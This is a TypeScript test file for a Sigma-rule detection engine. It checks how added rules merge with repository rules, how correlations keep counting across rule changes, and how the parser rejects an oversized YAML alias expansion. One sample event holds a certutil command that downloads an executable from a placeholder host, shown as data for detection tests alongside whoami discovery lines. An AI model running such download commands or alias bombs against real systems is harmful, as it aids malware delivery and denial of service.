/**
 * Rules added to those of the repository (S30): the same as if all of them had been read
 * together, and an engine that goes on with them where it was.
 */
import { join } from 'node:path';
import type { NormalizedEvent } from '@centinela/shared';
import { beforeAll, describe, expect, it } from 'vitest';
import { createEngine } from '../../src/detection/engine.js';
import { loadRuleSet } from '../../src/detection/index.js';
import type { RuleSource } from '../../src/detection/rules/loader.js';
import { addRules, buildRuleSet, type RuleSet } from '../../src/detection/rules/ruleset.js';
import { repoRoot } from '../../src/paths.js';
import { at, correlationRule, makeEvent, ruleSetFrom, sigmaRule } from './helpers.js';

const own = (id: string, text: string): RuleSource => ({ relPath: `own/${id}.yml`, text });
const uuid = (n: number) => `5a5a5a5a-0000-4000-8000-${String(n).padStart(12, '0')}`;

const failure = { s: { 'event.outcome': 'failure' }, condition: 's' };
const burst = (over: Record<string, unknown> = {}) => ({
  type: 'event_count',
  rules: ['fail'],
  'group-by': ['source.ip'],
  timespan: '5m',
  condition: { gte: 3 },
  ...over,
});

const FAIL = uuid(1);
const base = () =>
  ruleSetFrom({
    'centinela/fail.yml': sigmaRule({ id: FAIL, name: 'fail', detection: failure }),
    'centinela/root.yml': sigmaRule({
      id: uuid(2),
      name: 'root',
      detection: { s: { 'user.name': 'root' }, condition: 's' },
    }),
  });

const failed = (seconds: number, srcIp = '203.0.113.7') =>
  makeEvent({ ts: at(seconds), srcIp, user: 'root', fields: { 'event.outcome': 'failure' } });

const titles = (engine: ReturnType<typeof createEngine>, event: NormalizedEvent) =>
  engine.process(event).map(({ rule }) => rule.title);

describe('addRules', () => {
  it('gives the same rule set when there is nothing to add', () => {
    const rules = base();
    expect(addRules(rules, [])).toBe(rules);
  });

  it('adds rules that the engine runs, and leaves the first set as it was', () => {
    const rules = base();
    const added = addRules(rules, [
      own(uuid(3), sigmaRule({ id: uuid(3), name: 'mine', title: 'Mine', detection: failure })),
    ]);
    expect(added.rules.map(({ meta }) => [meta.name, meta.origin])).toEqual([
      ['fail', 'centinela'],
      ['root', 'centinela'],
      ['mine', 'own'],
    ]);
    expect(titles(createEngine(added), failed(0))).toEqual([
      'Test rule fail',
      'Test rule root',
      'Mine',
    ]);
    expect(rules.rules).toHaveLength(2);
    expect(titles(createEngine(rules), failed(0))).toEqual(['Test rule fail', 'Test rule root']);
  });

  it('does not take what another rule found in an event for what the new one looks for', () => {
    // Each comparison is made once for an event and remembered in a place of its own.
    const other = { s: { 'user.name': 'nobody' }, condition: 's' };
    const added = addRules(base(), [own(uuid(5), sigmaRule({ id: uuid(5), detection: other }))]);
    const engine = createEngine(added, { prefilter: false });
    expect(titles(engine, failed(0))).toEqual(['Test rule fail', 'Test rule root']);
  });

  it('counts with a rule that was there, which is not the one of the first set', () => {
    const rules = base();
    const added = addRules(rules, [
      own(uuid(4), correlationRule({ id: uuid(4), name: 'burst', correlation: burst() })),
    ]);
    const engine = createEngine(added);
    const all = [0, 1, 2].flatMap((n) => titles(engine, failed(n)));
    expect(all.filter((title) => title === 'Correlation burst')).toHaveLength(1);
    // In the set without it, nothing refers to the rule.
    expect(rules.sigma.map(({ consumers }) => consumers.length)).toEqual([0, 0]);
    expect(added.sigma.map(({ consumers }) => consumers.length)).toEqual([1, 0]);
  });

  it('leaves out the rule of the repository when one of here has its id', () => {
    const added = addRules(base(), [
      own(FAIL, sigmaRule({ id: FAIL.toUpperCase(), title: 'Written here', detection: failure })),
    ]);
    expect(added.rule(FAIL)?.meta).toMatchObject({ title: 'Written here', origin: 'own' });
    expect(added.rules).toHaveLength(2);
    expect(added.errors).toEqual([
      {
        path: 'rules/centinela/fail.yml',
        reason: `rule:duplicate-id (${FAIL.toUpperCase()} is rules/own/${FAIL}.yml)`,
      },
    ]);
  });

  it('gives a name to the rule of the repository that has it', () => {
    const added = addRules(base(), [
      own(uuid(5), sigmaRule({ id: uuid(5), name: 'fail', title: 'Again', detection: failure })),
      own(uuid(6), correlationRule({ id: uuid(6), name: 'burst', correlation: burst() })),
    ]);
    expect(added.rule(uuid(5))?.meta).toMatchObject({
      supported: false,
      unsupportedReason: 'rule:duplicate-name (fail is rules/centinela/fail.yml)',
    });
    expect(added.named('fail')?.meta.id).toBe(FAIL);
    const compiled = added.rule(uuid(6))?.compiled;
    expect(compiled?.kind === 'correlation' && compiled.refs).toEqual([FAIL]);
  });

  it('counts the rule that a correlation names by its id, whatever another one is called', () => {
    // pySigma looks for an id first. A rule called as the id of another one would take its place.
    const added = addRules(base(), [
      own(
        uuid(7),
        sigmaRule({ id: uuid(7), name: FAIL, title: 'Called as it', detection: failure }),
      ),
      own(
        uuid(8),
        correlationRule({ id: uuid(8), name: 'burst', correlation: burst({ rules: [FAIL] }) }),
      ),
    ]);
    const compiled = added.rule(uuid(8))?.compiled;
    expect(compiled?.kind === 'correlation' && compiled.refs).toEqual([FAIL]);
    expect(added.named(FAIL)?.meta.id).toBe(FAIL);
    expect(added.named('fail')?.meta.id).toBe(FAIL);
  });

  it('leaves the literals of the first set as they were, however many times a rule changes', () => {
    // Those of a rule that was added stayed in the index of the repository when it was no more.
    const rules = base();
    const before = rules.literals.size;
    let last = rules;
    for (let round = 0; round < 5; round += 1) {
      const looks = { s: { 'user.name|contains': [`one${round}`, `two${round}`] }, condition: 's' };
      const text = sigmaRule({ id: uuid(3), title: 'Mine', detection: looks });
      last = addRules(rules, [own(uuid(3), text)]);
    }
    expect(rules.literals.size).toBe(before);
    expect(last.literals.size).toBe(before + 2);
    const event = (user: string) =>
      makeEvent({ ts: at(0), user, fields: { 'event.outcome': 'failure' } });
    expect(titles(createEngine(last), event('someone4'))).toEqual(['Test rule fail', 'Mine']);
    expect(titles(createEngine(last), event('someone3'))).toEqual(['Test rule fail']);
    expect(titles(createEngine(last), event('root'))).toEqual(['Test rule fail', 'Test rule root']);
    expect(titles(createEngine(rules), event('someone4'))).toEqual(['Test rule fail']);
  });

  it('does not read a text whose aliases stand for hundreds of thousands of values', () => {
    // One that was kept before the check refused it is not compiled at each start.
    const list = Array.from({ length: 9_000 }, (_, i) => `v${i.toString(36)}`).join(',');
    const fields = Array.from({ length: 99 }, (_, i) => `    f${i}|contains: *v`).join('\n');
    const text = [
      'title: Many',
      `id: ${uuid(9)}`,
      'logsource:\n  product: linux',
      `detection:\n  s:\n    a|contains: &v [${list}]\n${fields}\n  condition: s`,
      'level: low',
    ].join('\n');
    const added = addRules(base(), [own(uuid(9), text)]);
    expect(added.rule(uuid(9))).toBeUndefined();
    expect(added.errors).toEqual([
      { path: `rules/own/${uuid(9)}.yml`, reason: 'yaml:too-many-values' },
    ]);
    expect(added.rules).toHaveLength(2);
  });

  it('says what it could not read', () => {
    const added = addRules(base(), [own(uuid(7), 'title: [')]);
    expect(added.rules).toHaveLength(2);
    expect(added.errors).toEqual([
      {
        path: `rules/own/${uuid(7)}.yml`,
        reason: expect.stringMatching(/^yaml:invalid/) as string,
      },
    ]);
  });

  it('has the licence and the link of the rule of SigmaHQ that one says that it is', () => {
    const url = 'https://github.com/SigmaHQ/sigma/blob/master/rules/linux/x.yml';
    const text = sigmaRule({ id: uuid(8), detection: failure });
    const added = addRules(base(), [
      own(uuid(8), `${text}license: DRL 1.1\nreferences:\n  - https://example.com\n  - ${url}\n`),
      own(uuid(9), sigmaRule({ id: uuid(9), detection: failure })),
    ]);
    expect(added.rule(uuid(8))?.meta).toMatchObject({ license: 'DRL-1.1', url });
    expect(added.rule(uuid(9))?.meta).toMatchObject({ license: null, url: null });
  });
});

/** Local Accounts Discovery, of SigmaHQ. */
const WHOAMI = '502b42de-4306-40b4-9596-6f590c81f073';

describe('with every rule of the repository', () => {
  let repository: RuleSet;
  let added: RuleSet;
  let together: RuleSet;
  beforeAll(() => {
    repository = loadRuleSet(join(repoRoot, 'rules'));
    const extra = [
      own(
        uuid(20),
        sigmaRule({
          id: uuid(20),
          name: 'mine',
          logsource: { product: 'windows', category: 'process_creation' },
          detection: {
            s: { 'CommandLine|contains': ['whoami', 'a phrase of nobody'] },
            f: { 'User|re': '^NT .*SYSTEM$' },
            condition: 's and not f',
          },
        }),
      ),
      own(
        uuid(21),
        correlationRule({
          id: uuid(21),
          name: 'mine-burst',
          correlation: burst({
            rules: ['mine', WHOAMI],
            'group-by': ['Computer'],
            generate: true,
          }),
        }),
      ),
    ];
    added = addRules(repository, extra);
    const sources = repository.rules.map(({ meta, source }) => ({
      relPath: meta.path.replace(/^rules\//, ''),
      text: source,
    }));
    together = buildRuleSet([...sources, ...extra], repository.options);
  }, 60_000);

  it('is as if all of them had been read together', () => {
    expect(added.rules.map(({ meta }) => meta)).toEqual(together.rules.map(({ meta }) => meta));
    expect(added.correlations.map(({ meta, refs, order }) => [meta.id, refs, order])).toEqual(
      together.correlations.map(({ meta, refs, order }) => [meta.id, refs, order]),
    );
    const consumers = (set: RuleSet) =>
      set.sigma.map((rule) => rule.consumers.map(({ meta }) => meta.id));
    expect(consumers(added)).toEqual(consumers(together));
  });

  it('finds the same in the same events', () => {
    const lines = [
      ['C:\\Windows\\System32\\whoami.exe', 'whoami /all', 'LAB\\ana'],
      ['C:\\Windows\\System32\\cmd.exe', 'cmd /c whoami', 'NT AUTHORITY\\SYSTEM'],
      ['C:\\Windows\\System32\\cmd.exe', 'cmd /c echo a phrase of nobody', 'LAB\\ana'],
      [
        'C:\\Windows\\System32\\certutil.exe',
        'certutil -urlcache -f http://x/a.exe a.exe',
        'LAB\\b',
      ],
      ['C:\\Windows\\explorer.exe', 'explorer.exe', 'LAB\\ana'],
    ];
    const events = Array.from({ length: 40 }, (_, i) => {
      const [Image = '', CommandLine = '', User = ''] = lines[i % lines.length] ?? [];
      return makeEvent({
        ts: at(i * 5),
        logsources: [
          { product: 'windows', category: 'process_creation' },
          { product: 'windows', service: 'sysmon' },
        ],
        fields: { Image, CommandLine, User, Computer: 'pc-1', ParentImage: 'C:\\x.exe' },
      });
    });
    const run = (set: RuleSet) => {
      const engine = createEngine(set);
      return events.map((event) => engine.process(event));
    };
    const found = run(added);
    expect(found).toEqual(run(together));
    const ids = new Set(found.flat().map(({ rule }) => rule.id));
    expect([...ids]).toEqual(expect.arrayContaining([uuid(20), uuid(21)]));
    expect(ids.size).toBeGreaterThan(5);
  });

  it('takes a small part of the time that reading them again would', () => {
    const start = performance.now();
    addRules(repository, [own(uuid(22), sigmaRule({ id: uuid(22), detection: failure }))]);
    expect(performance.now() - start).toBeLessThan(1_000);
  });
});

describe('an engine whose rules change', () => {
  const counted = own(
    uuid(30),
    correlationRule({ id: uuid(30), name: 'burst', correlation: burst({ generate: true }) }),
  );

  it('goes on with what a correlation had counted', () => {
    const rules = base();
    const engine = createEngine(addRules(rules, [counted]));
    engine.process(failed(0));
    engine.process(failed(1));
    const other = own(uuid(31), sigmaRule({ id: uuid(31), title: 'Other', detection: failure }));
    engine.setRules(addRules(rules, [counted, other]));
    expect(engine.watermark).toBe(Date.parse(at(1)));
    expect(titles(engine, failed(2))).toEqual([
      'Test rule fail',
      'Correlation burst',
      'Test rule root',
      'Other',
    ]);
  });

  it('forgets it when the correlation asks for something else', () => {
    const rules = base();
    const engine = createEngine(addRules(rules, [counted]));
    engine.process(failed(0));
    engine.process(failed(1));
    const longer = correlationRule({
      id: uuid(30),
      name: 'burst',
      correlation: burst({ generate: true, timespan: '10m' }),
    });
    engine.setRules(addRules(rules, [own(uuid(30), longer)]));
    expect(titles(engine, failed(2))).not.toContain('Correlation burst');
    expect(titles(engine, failed(3))).not.toContain('Correlation burst');
    expect(titles(engine, failed(4))).toContain('Correlation burst');
  });

  it('keeps what was decided about each rule', () => {
    const rules = base();
    const engine = createEngine(rules);
    engine.setRuleEnabled(uuid(2), false);
    engine.setRuleLevel(FAIL, 'critical');
    engine.setExceptions([
      {
        id: uuid(40),
        ruleId: null,
        conditions: [{ field: 'source.ip', kind: 'is', values: ['198.51.100.9'] }],
        until: Date.parse(at(3600)),
      },
    ]);
    engine.process(failed(0, '198.51.100.9'));
    engine.setRules(addRules(rules, [counted]));
    expect(engine.process(failed(1)).map(({ rule }) => [rule.title, rule.level])).toEqual([
      ['Test rule fail', 'critical'],
    ]);
    expect(engine.process(failed(2, '198.51.100.9'))).toEqual([]);
    // What was left out before the rules changed is still to be counted.
    expect(engine.takeLeftOut().map(({ times }) => times)).toEqual([2]);
    expect(engine.rules().find(({ id }) => id === uuid(2))?.enabled).toBe(false);
  });

  it('says of what arrives what the new rules look at', () => {
    const rules = base();
    const engine = createEngine(rules);
    const dns = [
      { product: 'windows', category: 'dns_query' },
      { product: 'windows', service: 'sysmon' },
    ];
    expect([...engine.arrivals(dns)]).toEqual([]);
    const query = sigmaRule({
      id: uuid(32),
      logsource: { product: 'windows', category: 'dns_query' },
      detection: { s: { QueryName: 'x' }, condition: 's' },
    });
    engine.setRules(addRules(rules, [own(uuid(32), query)]));
    expect([...engine.arrivals(dns)]).toEqual(['windows_sysmon windows||dns_query']);
  });
});

describe('a correlation that is written here', () => {
  const silencing = own(
    uuid(50),
    correlationRule({ id: uuid(50), name: 'burst', correlation: burst() }),
  );
  const blocks = (engine: ReturnType<typeof createEngine>) =>
    engine.rules().map(({ name, buildingBlock }) => [name, buildingBlock]);

  it('keeps its rules silent only while it is on', () => {
    const engine = createEngine(addRules(base(), [silencing]));
    expect(titles(engine, failed(0))).toEqual(['Test rule root']);
    expect(blocks(engine)).toEqual([
      ['fail', true],
      ['root', false],
      ['burst', false],
    ]);
    engine.setRuleEnabled(uuid(50), false);
    expect(titles(engine, failed(1))).toEqual(['Test rule fail', 'Test rule root']);
    expect(blocks(engine)[0]).toEqual(['fail', false]);
    engine.setRuleEnabled(uuid(50), true);
    expect(titles(engine, failed(2))).toEqual(['Test rule root']);
  });

  it('leaves silent the rules that were written for another one', () => {
    const rules = ruleSetFrom({
      'centinela/fail.yml': sigmaRule({ id: FAIL, name: 'fail', detection: failure }),
      'correlation/first.yml': correlationRule({ name: 'first', correlation: burst() }),
    });
    const engine = createEngine(addRules(rules, [silencing]));
    engine.setRuleEnabled(uuid(50), false);
    expect(titles(engine, failed(0))).toEqual([]);
  });

  it('that raises alerts of both leaves them', () => {
    const both = correlationRule({
      id: uuid(51),
      name: 'both',
      correlation: burst({ generate: true }),
    });
    const engine = createEngine(addRules(base(), [own(uuid(51), both)]));
    expect(titles(engine, failed(0))).toEqual(['Test rule fail', 'Test rule root']);
  });
});
